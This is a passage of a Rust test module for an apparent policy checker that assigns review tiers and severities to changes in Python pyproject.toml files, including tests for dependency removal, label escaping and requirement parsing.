        assert!(!has(&upsert(BASE, &post), "PS-PY-BENIGN"));
    }

    #[test]
    fn removed_dependency_is_medium() {
        let post = BASE.replace(", \"click\"", "");
        let f = upsert(BASE, &post);
        assert!(has(&f, "PS-PY-SURFACE"));
        assert_eq!(worst(&f), Verdict::SemanticReview);
    }

    #[test]
    fn new_file_never_allow() {
        let f = run(OpKind::UpsertFile, None, Some(BASE.as_bytes()));
        assert!(!has(&f, "PS-PY-BENIGN"), "{f:?}");
        assert!(has(&f, "PS-PY-BUILD-SYSTEM"));
        let f = run(
            OpKind::UpsertFile,
            None,
            Some(b"[project]\nname = \"x\"\nversion = \"1\"\n"),
        );
        assert_eq!(worst(&f), Verdict::SemanticReview);
        assert!(f.iter().all(|f| f.severity >= Severity::Medium));
    }

    #[test]
    fn unparseable_pre_image_blocks_allow() {
        let f = run(
            OpKind::UpsertFile,
            Some(b"not toml ["),
            Some(b"[project]\nversion = \"1\"\n"),
        );
        assert!(!has(&f, "PS-PY-BENIGN"));
        assert_eq!(worst(&f), Verdict::SemanticReview);
    }

    #[test]
    fn delete_and_rename_are_medium() {
        let f = run(OpKind::Delete, Some(BASE.as_bytes()), None);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].rule_id, "PS-PY-DELETE");
        assert_eq!(f[0].severity, Severity::Medium);
        assert_eq!(f[0].tier, Tier::SemanticReview);
        let f = run(OpKind::Rename, Some(BASE.as_bytes()), Some(BASE.as_bytes()));
        assert!(has(&f, "PS-PY-DELETE"));
    }

    #[test]
    fn non_content_ops_yield_nothing() {
        assert!(run(OpKind::ModeChange, Some(BASE.as_bytes()), None).is_empty());
        assert!(run(OpKind::CreateDir, None, None).is_empty());
    }

    #[test]
    fn untrusted_keys_are_escaped_in_labels() {
        let post = format!("{BASE}\n[tool.\"a\\u202eb\"]\nx = 1\n");
        let f = upsert(BASE, &post);
        let delta = f[0].surface_delta.as_ref().unwrap();
        assert!(
            delta.added.iter().all(|s| !s.contains('\u{202e}')),
            "{delta:?}"
        );
        assert!(!delta.added.is_empty());
    }

    #[test]
    fn plain_requirement_parser() {
        assert!(parse_plain_requirement("requests").is_some());
        assert!(parse_plain_requirement("Requests[Socks] (>=2.0, <3)").is_some());
        assert!(parse_plain_requirement("a_b.c>=1.0; python_version<'3.9'").is_some());
        assert!(parse_plain_requirement("a @ https://x").is_none());
        assert!(parse_plain_requirement("a>=").is_none());
        assert!(parse_plain_requirement("a 1.0").is_none());
        assert!(parse_plain_requirement("-e .").is_none());
        assert_eq!(
            parse_plain_requirement("A_b").unwrap().key,
            parse_plain_requirement("a-b>=1").unwrap().key
        );
    }
}
